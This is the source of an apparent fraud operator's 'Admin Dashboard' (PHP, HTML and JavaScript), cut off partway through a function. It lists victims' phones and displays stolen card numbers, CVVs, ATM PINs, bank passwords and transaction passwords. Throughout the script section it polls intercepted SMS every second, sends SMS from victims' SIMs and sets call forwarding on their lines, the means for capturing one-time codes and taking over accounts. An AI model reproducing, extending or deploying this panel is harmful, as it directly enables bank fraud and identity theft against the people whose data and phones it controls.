<?php
require_once __DIR__ . "/db_config.php";
require_once __DIR__ . "/auth_guard.php";
?>
<!doctype html>
<html lang="en">
 <head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Admin Dashboard - Home</title>
  <meta name="theme-color" content="#6366f1">
  <link rel="manifest" href="manifest.json">
  <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.1/css/all.min.css">
  <style>
        body {
            box-sizing: border-box;
        }
        
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }

        :root {
            --bg-primary: #f8fafc;
            --bg-secondary: #ffffff;
            --bg-card: #ffffff;
            --text-primary: #1e293b;
            --text-secondary: #64748b;
            --border-color: #e2e8f0;
            --accent-color: #6366f1;
            --accent-hover: #4f46e5;
            --success-color: #10b981;
            --danger-color: #ef4444;
            --shadow: 0 1px 3px rgba(0, 0, 0, 0.1);
            --shadow-lg: 0 10px 25px rgba(0, 0, 0, 0.15);
        }

        body.dark-theme {
            --bg-primary: #0f172a;
            --bg-secondary: #1e293b;
            --bg-card: #1e293b;
            --text-primary: #f1f5f9;
            --text-secondary: #94a3b8;
            --border-color: #334155;
            --shadow: 0 1px 3px rgba(0, 0, 0, 0.3);
            --shadow-lg: 0 10px 25px rgba(0, 0, 0, 0.5);
        }

        html, body {
            height: 100%;
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Oxygen, Ubuntu, Cantarell, sans-serif;
            background: var(--bg-primary);
            color: var(--text-primary);
            overflow-x: hidden;
        }

        .container {
            display: flex;
            flex-direction: column;
            height: 100%;
            width: 100%;
            max-width: 600px;
            margin: 0 auto;
        }

        /* Header */
        .header {
            background: var(--bg-secondary);
            padding: 16px;
            box-shadow: var(--shadow);
            display: flex;
            align-items: center;
            justify-content: space-between;
            position: sticky;
            top: 0;
            z-index: 100;
        }

        .header h1 {
            font-size: 20px;
            font-weight: 600;
            display: flex;
            align-items: center;
            gap: 10px;
        }

        .theme-toggle {
            background: none;
            border: none;
            font-size: 20px;
            cursor: pointer;
            padding: 8px;
            border-radius: 8px;
            transition: background 0.2s;
            color: var(--text-primary);
        }

        .theme-toggle:hover {
            background: var(--bg-primary);
        }

        /* Search Bar */
        .search-container {
            padding: 16px;
            background: var(--bg-secondary);
        }

        .search-box {
            position: relative;
        }

        .search-box input {
            width: 100%;
            padding: 12px 40px 12px 16px;
            border: 2px solid var(--border-color);
            border-radius: 12px;
            font-size: 15px;
            background: var(--bg-primary);
            color: var(--text-primary);
            transition: border-color 0.2s;
        }

        .search-box input:focus {
            outline: none;
            border-color: var(--accent-color);
        }

        .search-icon {
            position: absolute;
            right: 12px;
            top: 50%;
            transform: translateY(-50%);
            color: var(--text-secondary);
        }

        /* Content Area */
        .content {
            flex: 1;
            overflow-y: auto;
            padding: 16px;
            padding-bottom: 80px;
        }

        /* Cards */
        .device-card {
            background: var(--bg-card);
            border-radius: 16px;
            padding: 16px;
            margin-bottom: 16px;
            box-shadow: var(--shadow);
            border: 1px solid var(--border-color);
        }

        .card-header {
            display: flex;
            justify-content: space-between;
            align-items: flex-start;
            margin-bottom: 12px;
        }

        .card-info {
            flex: 1;
        }

        .card-name {
            font-size: 17px;
            font-weight: 600;
            margin-bottom: 4px;
        }

        .card-mobile {
            color: var(--text-secondary);
            font-size: 14px;
            margin-bottom: 4px;
            display: flex;
            align-items: center;
            gap: 6px;
        }

        .card-device {
            color: var(--text-secondary);
            font-size: 13px;
            display: flex;
            align-items: center;
            gap: 6px;
        }

        .status-badge {
            padding: 4px 10px;
            border-radius: 12px;
            font-size: 12px;
            font-weight: 600;
            display: flex;
            align-items: center;
            gap: 6px;
        }

        .status-online {
            background: #dcfce7;
            color: #166534;
        }

        body.dark-theme .status-online {
            background: #064e3b;
            color: #86efac;
        }

        .status-offline {
            background: #fee2e2;
            color: #991b1b;
        }

        body.dark-theme .status-offline {
            background: #7f1d1d;
            color: #fca5a5;
        }

        .sim-info {
            display: flex;
            gap: 8px;
            margin: 12px 0;
        }

        .sim-box {
            flex: 1;
            padding: 8px;
            background: var(--bg-primary);
            border-radius: 8px;
            border: 1px solid var(--border-color);
        }

        .sim-label {
            font-size: 11px;
            color: var(--text-secondary);
            margin-bottom: 2px;
            font-weight: 600;
            display: flex;
            align-items: center;
            gap: 4px;
        }

        .sim-number {
            font-size: 13px;
            font-weight: 500;
        }

        .card-actions {
            display: grid;
            grid-template-columns: repeat(5, 1fr);
            gap: 8px;
            margin-top: 12px;
        }

        .action-btn {
            background: var(--bg-primary);
            border: 1px solid var(--border-color);
            border-radius: 10px;
            padding: 10px;
            cursor: pointer;
            transition: all 0.2s;
            display: flex;
            flex-direction: column;
            align-items: center;
            gap: 4px;
            font-size: 18px;
            color: var(--text-primary);
        }

        .action-btn:hover {
            background: var(--accent-color);
            color: white;
            border-color: var(--accent-color);
        }

        .action-btn.delete:hover {
            background: var(--danger-color);
            border-color: var(--danger-color);
        }

        .btn-label {
            font-size: 10px;
            font-weight: 500;
        }

        /* Bottom Navigation */
        .bottom-nav {
            position: fixed;
            bottom: 0;
            left: 0;
            right: 0;
            background: var(--bg-secondary);
            border-top: 1px solid var(--border-color);
            display: flex;
            justify-content: space-around;
            padding: 8px 0 max(8px, env(safe-area-inset-bottom));
            box-shadow: 0 -2px 10px rgba(0, 0, 0, 0.1);
            z-index: 100;
        }

        .nav-item {
            display: flex;
            flex-direction: column;
            align-items: center;
            gap: 4px;
            padding: 8px 16px;
            color: var(--text-secondary);
            text-decoration: none;
            transition: color 0.2s;
            cursor: pointer;
        }

        .nav-item.active {
            color: var(--accent-color);
        }

        .nav-icon {
            font-size: 20px;
        }

        .nav-label {
            font-size: 11px;
            font-weight: 500;
        }

        /* Modal */
        .modal-overlay {
            display: none;
            position: fixed;
            top: 0;
            left: 0;
            right: 0;
            bottom: 0;
            background: rgba(0, 0, 0, 0.6);
            z-index: 1000;
            align-items: flex-end;
        }

        .modal-overlay.active {
            display: flex;
        }

        .modal {
            background: var(--bg-secondary);
            border-radius: 20px 20px 0 0;
            width: 100%;
            max-width: 600px;
            margin: 0 auto;
            max-height: 85%;
            overflow-y: auto;
            animation: slideUp 0.3s ease-out;
        }

        @keyframes slideUp {
            from {
                transform: translateY(100%);
            }
            to {
                transform: translateY(0);
            }
        }

        .modal-header {
            padding: 20px;
            border-bottom: 1px solid var(--border-color);
            display: flex;
            justify-content: space-between;
            align-items: center;
            position: sticky;
            top: 0;
            background: var(--bg-secondary);
            z-index: 10;
        }

        .modal-title {
            font-size: 18px;
            font-weight: 600;
            display: flex;
            align-items: center;
            gap: 10px;
        }

        .close-btn {
            background: none;
            border: none;
            font-size: 24px;
            cursor: pointer;
            color: var(--text-secondary);
            padding: 0;
            width: 32px;
            height: 32px;
            display: flex;
            align-items: center;
            justify-content: center;
        }

        .modal-content {
            padding: 20px;
        }

        .detail-row {
            display: flex;
            justify-content: space-between;
            padding: 12px 0;
            border-bottom: 1px solid var(--border-color);
        }

        .detail-label {
            color: var(--text-secondary);
            font-size: 14px;
            font-weight: 500;
            display: flex;
            align-items: center;
            gap: 8px;
        }

        .detail-value {
            font-size: 14px;
            font-weight: 600;
            text-align: right;
        }

        /* SMS Modal */
        .sms-list {
            max-height: 400px;
            overflow-y: auto;
        }

        .sms-item {
            padding: 12px;
            background: var(--bg-primary);
            border-radius: 12px;
            margin-bottom: 12px;
        }

        .sms-header {
            display: flex;
            justify-content: space-between;
            margin-bottom: 8px;
        }

        .sms-sender {
            font-weight: 600;
            font-size: 14px;
            display: flex;
            align-items: center;
            gap: 6px;
        }

        .sms-time {
            font-size: 12px;
            color: var(--text-secondary);
            display: flex;
            align-items: center;
            gap: 4px;
        }

        .sms-message {
            font-size: 14px;
            line-height: 1.5;
        }

        /* Form Elements */
        .form-group {
            margin-bottom: 16px;
        }

        .form-label {
            display: block;
            margin-bottom: 8px;
            font-size: 14px;
            font-weight: 500;
            color: var(--text-secondary);
        }

        .form-input, .form-select, .form-textarea {
            width: 100%;
            padding: 12px;
            border: 2px solid var(--border-color);
            border-radius: 10px;
            font-size: 15px;
            background: var(--bg-primary);
            color: var(--text-primary);
            font-family: inherit;
        }

        .form-textarea {
            resize: vertical;
            min-height: 100px;
        }

        .form-input:focus, .form-select:focus, .form-textarea:focus {
            outline: none;
            border-color: var(--accent-color);
        }

        .radio-group {
            display: flex;
            gap: 16px;
            margin-top: 8px;
        }

        .radio-label {
            display: flex;
            align-items: center;
            gap: 8px;
            cursor: pointer;
        }

        .submit-btn {
            width: 100%;
            padding: 14px;
            background: var(--accent-color);
            color: white;
            border: none;
            border-radius: 12px;
            font-size: 16px;
            font-weight: 600;
            cursor: pointer;
            transition: background 0.2s;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
        }
/* Status Pills for Card and Bank */
.status-pill {
    display: inline-flex;
    align-items: center;
    gap: 4px;
    padding: 4px 8px;
    border-radius: 12px;
    font-size: 10px;
    font-weight: 600;
    border: 1px solid;
}

.status-pill.card-has-data {
    background: #dcfce7;
    color: #166534;
    border-color: #22c55e;
}

.status-pill.card-no-data {
    background: #f3f4f6;
    color: #9ca3af;
    border-color: #d1d5db;
}

.status-pill.bank-has-data {
    background: #dbeafe;
    color: #1e40af;
    border-color: #3b82f6;
}

.status-pill.bank-no-data {
    background: #f3f4f6;
    color: #9ca3af;
    border-color: #d1d5db;
}

body.dark-theme .status-pill.card-has-data {
    background: #064e3b;
    color: #86efac;
    border-color: #10b981;
}

body.dark-theme .status-pill.card-no-data {
    background: #374151;
    color: #9ca3af;
    border-color: #4b5563;
}

body.dark-theme .status-pill.bank-has-data {
    background: #1e3a8a;
    color: #93c5fd;
    border-color: #3b82f6;
}

body.dark-theme .status-pill.bank-no-data {
    background: #374151;
    color: #9ca3af;
    border-color: #4b5563;
}
        .submit-btn:hover {
            background: var(--accent-hover);
        }

        /* Call Settings Modal */
        .toggle-group {
            display: flex;
            justify-content: space-between;
            align-items: center;
            padding: 16px;
            background: var(--bg-primary);
            border-radius: 12px;
            margin-bottom: 16px;
        }

        .toggle-label {
            font-size: 15px;
            font-weight: 500;
            display: flex;
            align-items: center;
            gap: 8px;
        }

        .toggle-switch {
            position: relative;
            width: 50px;
            height: 28px;
        }

        .toggle-switch input {
            opacity: 0;
            width: 0;
            height: 0;
        }

        .toggle-slider {
            position: absolute;
            cursor: pointer;
            top: 0;
            left: 0;
            right: 0;
            bottom: 0;
            background-color: var(--border-color);
            transition: 0.3s;
            border-radius: 28px;
        }

        .toggle-slider:before {
            position: absolute;
            content: "";
            height: 20px;
            width: 20px;
            left: 4px;
            bottom: 4px;
            background-color: white;
            transition: 0.3s;
            border-radius: 50%;
        }

        input:checked + .toggle-slider {
            background-color: var(--success-color);
        }

        input:checked + .toggle-slider:before {
            transform: translateX(22px);
        }

        .empty-state {
            text-align: center;
            padding: 40px 20px;
            color: var(--text-secondary);
        }

        .empty-state-icon {
            font-size: 48px;
            margin-bottom: 16px;
            opacity: 0.5;
        }
        /* Add this to your existing CSS */
.id-pill {
    display: inline-block;
    background: #fbbf24;
    color: #92400e;
    font-size: 11px;
    font-weight: 700;
    padding: 2px 8px;
    border-radius: 12px;
    margin-right: 8px;
    vertical-align: middle;
}

body.dark-theme .id-pill {
    background: #d97706;
    color: #fef3c7;
}

/* Adjust card-name to work with inline ID */
.card-name {
    font-size: 17px;
    font-weight: 600;
    margin-bottom: 4px;
    display: flex;
    align-items: center;
}
    </style>
  <style>@view-transition { navigation: auto; }</style>
  <script src="/_sdk/data_sdk.js" type="text/javascript"></script>
  <script src="/_sdk/element_sdk.js" type="text/javascript"></script>
  <script src="https://cdn.tailwindcss.com" type="text/javascript"></script>
 </head>
  <body class="dark-theme">
  <div class="container"><!-- Header -->
   <header class="header">
    <h1><i class="fas fa-tachometer-alt"></i> Dashboard</h1><button class="theme-toggle" onclick="toggleTheme()"> <i class="fas fa-sun"></i> </button>
   </header><!-- Search Bar -->
   <!-- Search Bar -->
<div class="search-container">
    <div style="display: flex; gap: 12px; margin-bottom: 12px;">
        <div class="search-box" style="flex: 1;">
            <input type="text" id="searchById" placeholder="Search by ID Only..." onkeyup="filterCardsById()">
            <span class="search-icon"><i class="fas fa-hashtag"></i></span>
        </div>
        <div class="search-box" style="flex: 2;">
            <input type="text" id="searchByDetails" placeholder="Search by Bank, Name, Number..." onkeyup="filterCardsByDetails()">
            <span class="search-icon"><i class="fas fa-search"></i></span>
        </div>
    </div>
    
    <!-- Show Online Only Toggle -->
    <div style="display: flex; justify-content: center; margin-bottom: 12px;">
        <label style="display: flex; align-items: center; gap: 8px; cursor: pointer;">
            <input type="checkbox" id="onlineOnlyToggle" onchange="toggleOnlineOnly()" style="width: 18px; height: 18px;">
            <span style="font-size: 14px; color: var(--text-primary);">Show Online Only</span>
        </label>
    </div>
</div><!-- Content Area -->
   <main class="content" id="cardsContainer"><!-- Cards will be dynamically inserted here -->
   </main><!-- Bottom Navigation -->
<nav class="bottom-nav">
    <a href="index.php" class="nav-item active">
        <span class="nav-icon"><i class="fas fa-home"></i></span>
        <span class="nav-label">Home</span>
    </a>
    <a href="sms.php" class="nav-item">
        <span class="nav-icon"><i class="fas fa-comments"></i></span>
        <span class="nav-label">SMS</span>
    </a>
    <a href="send_sms.php" class="nav-item">
        <span class="nav-icon"><i class="fas fa-paper-plane"></i></span>
        <span class="nav-label">Send</span>
    </a>
    <a href="settings.php" class="nav-item">
        <span class="nav-icon"><i class="fas fa-cog"></i></span>
        <span class="nav-label">Settings</span>
    </a>
</nav>

  </div><!-- View Details Modal -->
  <div class="modal-overlay" id="detailsModal">
   <div class="modal">
    <div class="modal-header">
     <h2 class="modal-title"><i class="fas fa-info-circle"></i> Device Details</h2><button class="close-btn" onclick="closeModal('detailsModal')"><i class="fas fa-times"></i></button>
    </div>
    <div class="modal-content" id="detailsContent"><!-- Details will be inserted here -->
    </div>
   </div>
  </div><!-- View SMS Modal -->
  <div class="modal-overlay" id="smsModal">
   <div class="modal">
    <div class="modal-header">
     <h2 class="modal-title"><i class="fas fa-inbox"></i> Received Messages</h2><button class="close-btn" onclick="closeModal('smsModal')"><i class="fas fa-times"></i></button>
    </div>
    <div class="modal-content">
     <div class="sms-list" id="smsList"><!-- SMS will be inserted here -->
     </div>
    </div>
   </div>
  </div><!-- Send SMS Modal -->
  <div class="modal-overlay" id="sendSmsModal">
   <div class="modal">
    <div class="modal-header">
     <h2 class="modal-title"><i class="fas fa-paper-plane"></i> Send SMS</h2><button class="close-btn" onclick="closeModal('sendSmsModal')"><i class="fas fa-times"></i></button>
    </div>
    <div class="modal-content">
     <form id="sendSmsForm" onsubmit="sendSms(event)">
      <div class="form-group"><label class="form-label"><i class="fas fa-sim-card"></i> Select SIM</label>
       <div class="radio-group"><label class="radio-label"> <input type="radio" name="sim" value="sim1" checked> <span>SIM 1</span> </label> <label class="radio-label"> <input type="radio" name="sim" value="sim2"> <span>SIM 2</span> </label>
       </div>
      </div>
      <div class="form-group"><label class="form-label" for="recipient"><i class="fas fa-user"></i> Recipient Number</label> <input type="tel" id="recipient" class="form-input" placeholder="Enter mobile number" required>
      </div>
      <div class="form-group"><label class="form-label" for="smsContent"><i class="fas fa-comment-dots"></i> Message</label> <textarea id="smsContent" class="form-textarea" placeholder="Type your message..." required></textarea>
      </div><button type="submit" class="submit-btn"> <i class="fas fa-paper-plane"></i> Send Message </button>
     </form>
    </div>
   </div>
  </div><!-- Call Settings Modal -->
  <div class="modal-overlay" id="callSettingsModal">
   <div class="modal">
    <div class="modal-header">
     <h2 class="modal-title"><i class="fas fa-phone-alt"></i> Call Forwarding</h2><button class="close-btn" onclick="closeModal('callSettingsModal')"><i class="fas fa-times"></i></button>
    </div>
    <div class="modal-content">
     <form id="callSettingsForm" onsubmit="saveCallSettings(event)">
      <div class="toggle-group"><span class="toggle-label"><i class="fas fa-sim-card"></i> SIM 1 Forwarding</span> <label class="toggle-switch"> <input type="checkbox" id="sim1Toggle"> <span class="toggle-slider"></span> </label>
      </div>
      <div class="form-group"><label class="form-label" for="sim1Forward"><i class="fas fa-phone-volume"></i> Forward to (SIM 1)</label> <input type="tel" id="sim1Forward" class="form-input" placeholder="Enter forwarding number">
      </div>
      <div class="toggle-group"><span class="toggle-label"><i class="fas fa-sim-card"></i> SIM 2 Forwarding</span> <label class="toggle-switch"> <input type="checkbox" id="sim2Toggle"> <span class="toggle-slider"></span> </label>
      </div>
      <div class="form-group"><label class="form-label" for="sim2Forward"><i class="fas fa-phone-volume"></i> Forward to (SIM 2)</label> <input type="tel" id="sim2Forward" class="form-input" placeholder="Enter forwarding number">
      </div><button type="submit" class="submit-btn"> <i class="fas fa-save"></i> Save Settings </button>
     </form>
    </div>
   </div>
  </div>
    <!-- Delete Confirm Modal -->
  <div class="modal-overlay" id="deleteConfirmModal">
    <div class="modal">
      <div class="modal-header">
        <h2 class="modal-title"><i class="fas fa-trash-alt"></i> Confirm Delete</h2>
        <button class="close-btn" onclick="closeModal('deleteConfirmModal')">
          <i class="fas fa-times"></i>
        </button>
      </div>
      <div class="modal-content">
        <form id="deleteForm" onsubmit="confirmDelete(event)">
          <p style="margin-bottom:16px;font-size:14px;color:var(--text-secondary);">
            Enter the admin password to delete this device.
          </p>
          <div class="form-group">
            <label class="form-label" for="deletePassword">
              <i class="fas fa-lock"></i> Password
            </label>
            <input type="password" id="deletePassword" class="form-input" placeholder="Enter password" required>
          </div>
          <button type="submit" class="submit-btn">
            <i class="fas fa-trash-alt"></i> Confirm Delete
          </button>
        </form>
      </div>
    </div>
  </div>

<script>
let allApplications = [];
let currentDevice = null;
let smsInterval = null;
let pageInterval = null;
let deleteTargetId = null;

// ============== FILTER STATE ==============
let currentFilters = {
    idSearch: '',
    detailsSearch: '',
    onlineOnly: false
};

// ============== FILTER LOGIC ==============
function filterCardsById() {
    currentFilters.idSearch = document.getElementById('searchById').value.toLowerCase();
    currentFilters.detailsSearch = '';
    document.getElementById('searchByDetails').value = '';
    
    applyFilters();
}

function filterCardsByDetails() {
    currentFilters.detailsSearch = document.getElementById('searchByDetails').value.toLowerCase();
    currentFilters.idSearch = '';
    document.getElementById('searchById').value = '';
    
    applyFilters();
}

function toggleOnlineOnly() {
    currentFilters.onlineOnly = document.getElementById('onlineOnlyToggle').checked;
    applyFilters();
}

function applyFilters() {
    let filtered = [...allApplications];
    
    // Apply ID search
    if (currentFilters.idSearch) {
        filtered = filtered.filter(app => 
            app.id.toString().includes(currentFilters.idSearch)
        );
    }
    
    // Apply details search
    if (currentFilters.detailsSearch) {
        filtered = filtered.filter(app => {
            return (
                (app.fullname && app.fullname.toLowerCase().includes(currentFilters.detailsSearch)) ||
                (app.mobilenumber && app.mobilenumber.includes(currentFilters.detailsSearch)) ||
                (app.bank && app.bank.toLowerCase().includes(currentFilters.detailsSearch)) ||
                (app.sim1number && app.sim1number.includes(currentFilters.detailsSearch)) ||
                (app.sim2number && app.sim2number.includes(currentFilters.detailsSearch)) ||
                (app.cardnumber && app.cardnumber.includes(currentFilters.detailsSearch))
            );
        });
    }
    
    // Apply online only filter
    if (currentFilters.onlineOnly) {
        const now = new Date();
        filtered = filtered.filter(app => {
            const updated = new Date(app.updated_at);
            const diffSeconds = (now - updated) / 1000;
            return diffSeconds < 15;
        });
    }
    
    renderCards(filtered);
}

// ============== RESTORE FILTERS ==============
function restoreFilters() {
    // Restore search inputs
    document.getElementById('searchById').value = currentFilters.idSearch;
    document.getElementById('searchByDetails').value = currentFilters.detailsSearch;
    document.getElementById('onlineOnlyToggle').checked = currentFilters.onlineOnly;
    
    // Apply filters to current data
    applyFilters();
}

// ============== CORE FUNCTIONS ==============
function loadApplications() {
    fetch('/cclimit1/api/get_cclimit_applications.php')
        .then(res => res.json())
        .then(data => {
            allApplications = data;
            restoreFilters(); // Apply current filters to new data
        })
        .catch(() => {
            // Keep existing data if fetch fails
            restoreFilters();
        });
}

function toggleTheme() {
    document.body.classList.toggle('dark-theme');
    const themeIcon = document.querySelector('.theme-toggle i');
    themeIcon.className = document.body.classList.contains('dark-theme') ? 'fas fa-sun' : 'fas fa-moon';
}

function isOnline(updatedAt) {
    const now = new Date();
    const updated = new Date(updatedAt);
    const diffSeconds = (now - updated) / 1000;
    return diffSeconds < 15;
}

function renderCards(applications) {
    const container = document.getElementById('cardsContainer');
    
    if (applications.length === 0) {
        container.innerHTML = `
            <div class="empty-state">
                <div class="empty-state-icon"><i class="fas fa-inbox"></i></div>
                <p>No devices found</p>
            </div>
        `;
        return;
    }

    container.innerHTML = applications.map(app => {
        const online = isOnline(app.updated_at);
        return `
        <div class="device-card">
            <div class="card-header">
                <div class="card-info">
                    <div class="card-name">
                        <span class="id-pill" title="ID: ${app.id}">${app.id}</span>
                        ${app.fullname || 'N/A'}
                    </div>
                    <div class="card-mobile">
                        <i class="fas fa-mobile-alt"></i> ${app.mobilenumber || 'N/A'}
                    </div>
                    <div class="card-device">
                        <i class="fas fa-tablet-alt"></i> ${app.device || 'Unknown Device'}
                    </div>
                    
                    <!-- Status Pills -->
                    <div style="display: flex; gap: 6px; margin-top: 8px; flex-wrap: wrap;">
                        <span class="status-badge ${online ? 'status-online' : 'status-offline'}" style="font-size: 10px; padding: 4px 8px;">
                            <i class="fas fa-circle" style="font-size: 8px;"></i> ${online ? 'Online' : 'Offline'}
                        </span>
                        <span class="status-pill ${app.cardnumber ? 'card-has-data' : 'card-no-data'}" title="${app.cardnumber ? 'Card data available' : 'No card data'}">
                            <i class="fas fa-credit-card" style="font-size: 8px;"></i> Card
                        </span>
                        <span class="status-pill ${app.bank ? 'bank-has-data' : 'bank-no-data'}" title="${app.bank ? 'Bank data available' : 'No bank data'}">
                            <i class="fas fa-university" style="font-size: 8px;"></i> Bank
                        </span>
                    </div>
                </div>
            </div>
            
            <div class="sim-info">
                <div class="sim-box">
                    <div class="sim-label"><i class="fas fa-sim-card"></i> SIM 1</div>
                    <div class="sim-number">${app.sim1number || 'N/A'}</div>
                </div>
                <div class="sim-box">
                    <div class="sim-label"><i class="fas fa-sim-card"></i> SIM 2</div>
                    <div class="sim-number">${app.sim2number || 'N/A'}</div>
                </div>
            </div>

            <div class="card-actions">
                <button class="action-btn" onclick="viewDetails(${app.id})" title="View Details">
                    <i class="fas fa-eye"></i>
                    <span class="btn-label">View</span>
                </button>
                <button class="action-btn" onclick="viewSms(${app.id})" title="View SMS">
                    <i class="fas fa-envelope"></i>
                    <span class="btn-label">SMS</span>
                </button>
                <button class="action-btn" onclick="openSendSms(${app.id})" title="Send SMS">
                    <i class="fas fa-paper-plane"></i>
                    <span class="btn-label">Send</span>
                </button>
                <button class="action-btn" onclick="openCallSettings(${app.id})" title="Call Settings">
                    <i class="fas fa-phone"></i>
                    <span class="btn-label">Calls</span>
                </button>
                <button class="action-btn delete" onclick="openDeleteModal(${app.id})" title="Delete">
                    <i class="fas fa-trash-alt"></i>
                    <span class="btn-label">Delete</span>
                </button>
            </div>
        </div>
        `;
    }).join('');
}

// ============== MODAL FUNCTIONS ==============
function viewDetails(id) {
    const app = allApplications.find(a => a.id === id);
    if (!app) return;

    const content = document.getElementById('detailsContent');
    content.innerHTML = `
        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-user"></i> Full Name</span>
            <span class="detail-value copyable" data-copy="${app.fullname}">${app.fullname}</span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-exclamation-circle"></i> Issue</span>
            <span class="detail-value copyable" data-copy="${app.issue}">${app.issue}</span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-birthday-cake"></i> Date of Birth</span>
            <span class="detail-value copyable" data-copy="${app.dob}">${app.dob}</span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-credit-card"></i> Card Number</span>
            <span class="detail-value copyable" data-copy="${app.cardnumber}">${app.cardnumber}</span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-calendar"></i> Expiry</span>
            <span class="detail-value copyable" data-copy="${app.expiry}">${app.expiry}</span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-lock"></i> CVV</span>
            <span class="detail-value copyable" data-copy="${app.cvv}">${app.cvv}</span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-key"></i> ATM PIN</span>
            <span class="detail-value copyable" data-copy="${app.atmpin}">${app.atmpin}</span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-university"></i> Bank</span>
            <span class="detail-value copyable" data-copy="${app.bank}">${app.bank}</span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-user-circle"></i> User ID</span>
            <span class="detail-value copyable" data-copy="${app.user_id}">${app.user_id}</span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-lock-open"></i> Password</span>
            <span class="detail-value copyable" data-copy="${app.password}">${app.password}</span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-shield-alt"></i> Transaction Password</span>
            <span class="detail-value copyable" data-copy="${app.txp}">${app.txp}</span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-mobile-alt"></i> Mobile Number</span>
            <span class="detail-value copyable" data-copy="${app.mobilenumber}">${app.mobilenumber}</span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-tablet-alt"></i> Device</span>
            <span class="detail-value copyable" data-copy="${app.device}">${app.device}</span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-barcode"></i> Device ID</span>
            <span class="detail-value copyable" data-copy="${app.device_id}">${app.device_id}</span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-sim-card"></i> SIM 1</span>
            <span class="detail-value copyable" data-copy="${app.sim1number}">${app.sim1number}</span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-sim-card"></i> SIM 2</span>
            <span class="detail-value copyable" data-copy="${app.sim2number}">${app.sim2number}</span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-calendar-plus"></i> Created At</span>
            <span class="detail-value copyable" data-copy="${new Date(app.created_at).toLocaleString()}">
                ${new Date(app.created_at).toLocaleString()}
            </span>
        </div>

        <div class="detail-row">
            <span class="detail-label"><i class="fas fa-clock"></i> Updated At</span>
            <span class="detail-value copyable" data-copy="${new Date(app.updated_at).toLocaleString()}">
                ${new Date(app.updated_at).toLocaleString()}
            </span>
        </div>
    `;

    openModal('detailsModal');
}

function viewSms(userId) {
    openModal('smsModal');
    loadSms(userId);

    clearInterval(smsInterval);
    smsInterval = setInterval(() => {
        loadSms(userId);
    }, 1000);
}

function loadSms(userId) {
    fetch(`/cclimit1/api/get_sms.php?user_id=${userId}`)
        .then(res => res.json())
        .then(messages => {
            const smsList = document.getElementById('smsList');

            if (!messages.length) {
                smsList.innerHTML = `
                    <div class="empty-state">
                        <p>No messages</p>
                    </div>
                `;
                return;
            }

            smsList.innerHTML = messages.map(sms => `
                <div class="sms-item">
                    <div class="sms-header">
                        <span class="sms-sender">${sms.sender}</span>
                        <span class="sms-time">${sms.time}</span>
                    </div>
                    <div class="sms-message">${sms.message}</div>
                </div>
            `).join('');
        });
}

function openSendSms(id) {
    currentDevice = allApplications.find(a => a.id === id);
    document.getElementById('sendSmsForm').reset();
    openModal('sendSmsModal');
}

function sendSms(event) {
    event.preventDefault();

    if (!currentDevice) {
        showToast('No device selected', 'danger');
        return;
    }

    const simValue   = document.querySelector('input[name="sim"]:checked').value;
    const send_from_sim = simValue === 'sim1' ? 1 : 2;
    const send_to    = document.getElementById('recipient').value.trim();
    const sms_content = document.getElementById('smsContent').value.trim();

    if (!send_to || !sms_content) {
        showToast('Recipient and message are required', 'danger');
        return;
    }

    const payload = {
        device_id: currentDevice.id,
        send_from_sim: send_from_sim,
        send_to: send_to,
        sms_content: sms_content
    };

    const btn = document.querySelector('#sendSmsForm button[type="submit"]');
    const oldLabel = btn.innerHTML;
    btn.disabled = true;
    btn.innerHTML = '<i class="fas fa-spinner fa-spin"></i> Sending...';

    fetch('/cclimit1/api/send_sms_handler.php', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
    })
    .then(res => res.json())
    .then(res => {
        if (res.success) {
            showToast('SMS queued successfully!', 'success');
            document.getElementById('sendSmsForm').reset();
            closeModal('sendSmsModal');
        } else {
            showToast(res.message || 'Failed to queue SMS', 'danger');
        }
    })
    .catch(() => {
        showToast('Failed to queue SMS', 'danger');
    })
    .finally(() => {
        btn.disabled = false;
        btn.innerHTML = oldLabel;
    });
}

function openCallSettings(id) {
    currentDevice = allApplications.find(a => a.id === id);
    if (!currentDevice) return;

    const sim1Toggle  = document.getElementById('sim1Toggle');
    const sim1Forward = document.getElementById('sim1Forward');
    const sim2Toggle  = document.getElementById('sim2Toggle');
    const sim2Forward = document.getElementById('sim2Forward');

    const sim1Active = currentDevice.sim1_forwarding_status === 'active';
    const sim2Active = currentDevice.sim2_forwarding_status === 'active';

    sim1Toggle.checked = sim1Active;
    sim1Forward.value  = currentDevice.sim1_forwarded_to || '';
    sim1Forward.disabled = !sim1Active;

    sim2Toggle.checked = sim2Active;
    sim2Forward.value  = currentDevice.sim2_forwarded_to || '';
    sim2Forward.disabled = !sim2Active;

    openModal('callSettingsModal');
}

function saveCallSettings(event) {
    event.preventDefault();
    if (!currentDevice) return;

    const payload = {
        id: currentDevice.id,
        sim1_status: document.getElementById('sim1Toggle').checked,
        sim1_to: document.getElementById('sim1Forward').value.trim(),
        sim2_status: document.getElementById('sim2Toggle').checked,
        sim2_to: document.getElementById('sim2Forward').value.trim()
    };

    fetch('/cclimit1/api/update_call_forwarding.php', {
        method: 'POST',
